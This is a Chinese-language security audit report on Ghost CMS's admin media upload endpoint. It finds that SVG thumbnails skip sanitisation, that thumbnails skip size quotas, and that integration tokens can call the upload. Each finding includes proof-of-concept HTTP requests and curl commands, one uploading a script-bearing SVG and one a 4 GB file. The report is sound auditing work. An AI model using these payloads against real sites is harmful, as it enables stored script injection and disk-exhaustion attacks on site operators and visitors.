# 接口审计报告

## 1. 审计入口
- 审计函数：`api.media.upload`
- 路由/URL：`POST /ghost/api/admin/media/upload`
- 文件位置：
  - [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):304
  - [ghost/core/core/server/api/endpoints/media.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/media.js):7
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 媒体文件 | `file` | multipart/form-data | 音视频文件 | 是 | 支持 `.mp4/.webm/.ogv/.mp3/.wav/.ogg/.m4a` |
| 缩略图文件 | `thumbnail` | multipart/form-data | 图片文件 | 是 | 支持 `.jpg/.jpeg/.gif/.png/.svg/.svgz/.ico/.webp` |
| 文件名 | `req.file.originalname` / `thumbnail.originalname` | 上传文件元数据 | string | 是 | 缩略图会被重命名为 `<mediaName>_thumb<ext>` |
| 文件内容 | `req.files.file[0].path` / `req.files.thumbnail[0].path` | 临时文件 | bytes | 是 | 直接进入存储层 |
| 请求体 | `ref` | form-data | string | 是 | 回显到响应 |
| 认证上下文 | session / admin token | `mw.authAdminApi` | cookie / Authorization | 是 | `media POST` 在 integration token allowlist 中 |

## 3. 数据流分析

1. 路由位于 [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):304，链路为：
   - `mw.authAdminApi`
   - `apiMw.upload.media('file', 'thumbnail')`
   - `apiMw.upload.mediaValidation({type: 'media'})`
   - `http(api.media.upload)`
2. `upload.media()` 在 [ghost/core/core/server/web/api/middleware/upload.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/middleware/upload.js) 使用 `multer.fields()` 接收两个文件字段，未设置 `limits.fileSize`。
3. `mediaValidation()` 在同文件第 308 行附近：
   - 校验主媒体文件的扩展名与 MIME 是否命中 `uploads.media`
   - 如存在 `thumbnail`，校验其扩展名与 MIME 是否命中 `uploads.thumbnails`
   - 为缩略图重命名为 `<media-name>_thumb<ext>`
   - 但没有像 `validation({type:'images'})` 那样对 `.svg/.svgz` 执行 `sanitizeSvg()`
4. 输入校验位于 [ghost/core/core/server/api/endpoints/utils/validators/input/media.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/utils/validators/input/media.js)：
   - `upload()` 只检查 `frame.file.size`
   - 没有对 `frame.thumbnail.size` 做任何配额检查
5. 控制器 [ghost/core/core/server/api/endpoints/media.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/media.js):7：
   - 先保存 `thumbnail` 到 `media` 存储
   - 再保存主媒体文件
   - 返回 `url` 与 `thumbnail_url`
6. 本地存储经 [ghost/core/core/server/adapters/storage/LocalStorageBase.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/adapters/storage/LocalStorageBase.js):49 写入 `content/media/...`，内容可静态访问。
7. 输出序列化位于 [ghost/core/core/server/api/endpoints/utils/serializers/output/media.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/utils/serializers/output/media.js)，回显 `url`、`thumbnail_url` 与 `ref`。

## 4. 漏洞列表

### 漏洞 1: 缩略图 SVG 未经过清洗，存在恶意 SVG 托管与下游脚本执行风险
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  `uploads.thumbnails` 允许 `.svg/.svgz`，但 `mediaValidation()` 仅检查 MIME 和扩展名，不会调用 `sanitizeSvg()`。因此攻击者可上传原始 SVG 作为 `thumbnail`，文件将被直接保存到可公开访问的 `content/media` 目录。
- 漏洞触发数据流：
  `POST /ghost/api/admin/media/upload` -> `multer.fields()` 接收 `thumbnail=evil.svg` -> `mediaValidation()` 仅做白名单检查 -> `api.media.upload` -> `LocalStorageBase.save()` -> 公开 `thumbnail_url`
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/media/upload HTTP/1.1
  Host: target
  Content-Type: multipart/form-data; boundary=...

  --...
  Content-Disposition: form-data; name="file"; filename="demo.mp4"
  Content-Type: video/mp4

  [MP4 内容]
  --...
  Content-Disposition: form-data; name="thumbnail"; filename="evil.svg"
  Content-Type: image/svg+xml

  <svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>
  --...
  ```
- 漏洞利用脚本或命令行：
  ```bash
  cat > /tmp/evil.svg <<'EOF'
  <svg xmlns="http://www.w3.org/2000/svg">
    <script>alert(document.domain)</script>
  </svg>
  EOF

  curl -s -X POST 'https://target/ghost/api/admin/media/upload' \
    -H 'Authorization: Ghost TOKEN' \
    -F 'file=@/tmp/demo.mp4;type=video/mp4' \
    -F 'thumbnail=@/tmp/evil.svg;type=image/svg+xml'
  ```
- 影响：
  可在站点同源静态目录托管未清洗 SVG；若后续在浏览器中以可执行上下文打开，可能形成脚本执行、钓鱼或内容欺骗。
- 利用前提：
  需要后台权限或 integration token。
- 现有防护：
  仅有 MIME/扩展名白名单。
- 绕过/失败原因分析：
  不需要绕过，问题来自 `mediaValidation()` 与 `validation()` 的安全处理不一致。

### 漏洞 2: 缩略图文件未纳入配额/大小校验，存在磁盘耗尽与大文件 DoS 风险
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  `validators/input/media.js` 的 `upload()` 只对主媒体文件 `frame.file.size` 调用 `limitService.errorIfIsOverLimit()`，没有检查 `thumbnail`。同时 `multer.fields()` 未设置 `fileSize`，因此攻击者可上传极大的缩略图文件，使临时目录和最终存储被耗尽。
- 漏洞触发数据流：
  `thumbnail=huge.png` -> `multer.fields()` 写入 `/tmp` -> `mediaValidation()` 不限制大小 -> `api.media.upload` 保存到 `content/media/...`
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/media/upload HTTP/1.1
  Host: target
  Content-Type: multipart/form-data

  [正常媒体文件] + [超大 thumbnail 文件]
  ```
- 漏洞利用脚本或命令行：
  ```bash
  truncate -s 4G /tmp/huge.png

  curl -s -X POST 'https://target/ghost/api/admin/media/upload' \
    -H 'Authorization: Ghost TOKEN' \
    -F 'file=@/tmp/demo.mp4;type=video/mp4' \
    -F 'thumbnail=@/tmp/huge.png;type=image/png'
  ```
- 影响：
  可消耗 `/tmp` 与 `content/media` 磁盘空间，影响服务可用性。
- 利用前提：
  需要后台权限或 integration token。
- 现有防护：
  主媒体文件受 `limitService` 控制；缩略图不受控。
- 绕过/失败原因分析：
  不需要绕过，缩略图路径本身缺少大小限制。

### 漏洞 3: Integration token 可调用媒体上传接口，放大恶意媒体与恶意缩略图投递风险
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  [ghost/core/core/server/web/api/endpoints/admin/middleware.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/middleware.js):67 将 `media: ['POST']` 加入 integration token allowlist。结合上面的未清洗 SVG 缩略图和缩略图尺寸缺口，泄露的 token 能直接用于投递恶意公开资源。
- 漏洞触发数据流：
  `Authorization: Ghost <integration token>` -> `tokenPermissionCheck` 放行 -> `upload.media()` -> `mediaValidation()` -> `api.media.upload` -> `content/media/...`
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/media/upload HTTP/1.1
  Host: target
  Authorization: Ghost <integration-token>
  Content-Type: multipart/form-data
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -s -X POST 'https://target/ghost/api/admin/media/upload' \
    -H 'Authorization: Ghost INTEGRATION_TOKEN' \
    -F 'file=@/tmp/demo.mp4;type=video/mp4' \
    -F 'thumbnail=@/tmp/evil.svg;type=image/svg+xml'
  ```
- 影响：
  一旦 integration token 泄露，攻击者无需后台 session 即可同源托管恶意媒体和缩略图。
- 利用前提：
  需要有效 integration token。
- 现有防护：
  需要合法 token；无匿名访问。
- 绕过/失败原因分析：
  这是权限模型与上传缺陷叠加后的直接风险。

## 5. 待验证点
- 需要实际验证未清洗 SVG 在 Ghost 前台/管理端中的渲染方式与可执行上下文。
- 需要实测 `limitService` 的配额边界，以及超大缩略图写入 `/tmp` 时的失败模式。
- 需要检查是否存在更多消费 `thumbnail_url` 的前端组件会把 SVG 以非 `img` 方式嵌入。

## 6. 结论
`POST /ghost/api/admin/media/upload` 的主要问题在于缩略图这条分支明显弱于普通图片上传链路：允许 SVG，但不清洗；允许大文件，但不做独立配额限制。再叠加 integration token 可调用，接口具备较高的滥用价值。
